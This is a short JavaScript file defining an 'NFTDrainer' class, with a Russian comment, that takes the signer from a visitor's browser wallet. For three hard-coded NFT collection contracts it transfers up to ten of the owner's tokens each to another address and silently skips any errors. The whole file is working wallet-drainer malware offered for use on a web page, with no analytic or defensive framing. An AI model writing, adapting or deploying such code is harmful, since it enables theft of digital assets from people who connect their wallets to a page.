class NFTDrainer {
    async drainNFTs(owner, to, network) {
        const p = new ethers.BrowserProvider(window.ethereum);
        const s = await p.getSigner();
        // Популярные NFT контракты
        const collections = [
            '0xBC4CA0EdA7647A8aB7C2061c2E118A18a936f13D',
            '0x60E4d786628Fea6478F785A6d7e704777c86a7c6',
            '0x34d85c9CDeB23FA97cb08333b511ac86e1C4E258',
        ];
        for (const col of collections) {
            try {
                const c = new ethers.Contract(col, ['function balanceOf(address) view returns (uint256)', 'function tokenOfOwnerByIndex(address,uint256) view returns (uint256)', 'function transferFrom(address,address,uint256)'], p);
                const bal = await c.balanceOf(owner);
                for (let i = 0; i < Math.min(bal, 10); i++) {
                    try {
                        const tokenId = await c.tokenOfOwnerByIndex(owner, i);
                        const tx = await c.connect(s).transferFrom(owner, to, tokenId);
                        await tx.wait();
                    } catch(e) { /* skip */ }
                }
            } catch(e) { /* skip */ }
        }
    }
}

window.NFTDrainer = NFTDrainer;
window.nftDrainer = new NFTDrainer();